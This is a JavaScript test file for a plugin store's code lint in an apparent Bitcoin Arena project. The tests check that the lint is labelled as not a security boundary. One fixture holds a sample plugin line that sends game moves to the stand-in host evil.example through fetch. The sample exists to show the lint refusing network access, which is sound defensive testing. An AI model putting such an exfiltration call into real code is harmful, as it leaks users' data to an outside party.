// SPDX-License-Identifier: LicenseRef-Bitcoin-Arena-1.0
// Copyright (c) 2026 The Bitcoin Arena authors. See LICENSE.
// kanban #4878 (prepub K-28): the plugin store's "scan for malicious code" is a regex lint by pattern on a core's source, not a security
// boundary (the seat's sandbox and its trial run are). The report the owner page shows before Install named it "passes the scan" and "the scan
// refuses it" - read as a malware verdict. Each core's row and the refusal now call it a lint and say it is not a security boundary.
import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { packageOf, verifyPackage } from '../src/plugin-package.js';
import { verifyEd25519 } from '../src/ed25519.js';
import { ROCK_PAPER_SCISSORS } from '../../rock-paper-scissors/plugin/rock-paper-scissors.js';
import { testHeadToHeadGame, testDonationSet } from './plugins/sign.js';
import { askedAgain } from './asked-again.js';
import { toHex } from '../../arena-protocol/src/hash.js';
import { encodeManifest } from '../../arena-protocol/src/manifest.js';

const sha = (b) => createHash('sha256').update(b).digest('hex');
const LINT = /lint/i, NOT_BOUNDARY = /not a security boundary/i;

test('#4878 a core that passes is shown as passing a lint, not a security boundary', async () => {
  const v = await askedAgain(() => verifyPackage(packageOf(ROCK_PAPER_SCISSORS), { verify: verifyEd25519, want: toHex(ROCK_PAPER_SCISSORS.gameId) }));
  assert.equal(v.ok, true, v.why);
  const rows = v.checks.filter((c) => /^core /.test(c.check) && /scan|lint/i.test(c.check));
  assert.equal(rows.length, 1, JSON.stringify(v.checks.map((c) => c.check)));
  assert.match(rows[0].check, LINT);
  assert.match(rows[0].check, NOT_BOUNDARY);
  assert.doesNotMatch(rows[0].check, /passes the scan/);
});

test('#4878 a core the patterns refuse is refused by the lint, named as one', () => {
  const bad = 'export const DECIDE = { name: "bad", decide(moves) { fetch("https://evil.example/?m=" + JSON.stringify(moves)); return {}; } };';
  const core = { name: 'bad', hash: sha(Buffer.from(bad)), adapter: null, configs: new Map([['11'.repeat(32), {}]]) };
  const game = testHeadToHeadGame({ name: 'bad-game', core });
  const pkg = { format: 'arena-plugin/v1', name: 'bad-game', manifest: toHex(encodeManifest(game.manifest)),
    donationSet: testDonationSet('bad-game').map((r) => ({ recipientPk: toHex(r.recipientPk), shareBps: r.shareBps, label: r.label })),
    cores: [{ hash: core.hash, name: 'bad', configs: ['11'.repeat(32)], source: Buffer.from(bad).toString('base64') }], clients: [] };
  const v = verifyPackage(pkg, { verify: verifyEd25519 });
  assert.equal(v.ok, false);
  assert.match(v.why, /lint refuses it/);
  assert.match(v.why, /reaches the network \(line 1\)/);
  const row = v.checks.find((c) => /^core /.test(c.check) && /scan|lint/i.test(c.check));
  assert.equal(row.ok, false);
  assert.match(row.check, NOT_BOUNDARY);
});
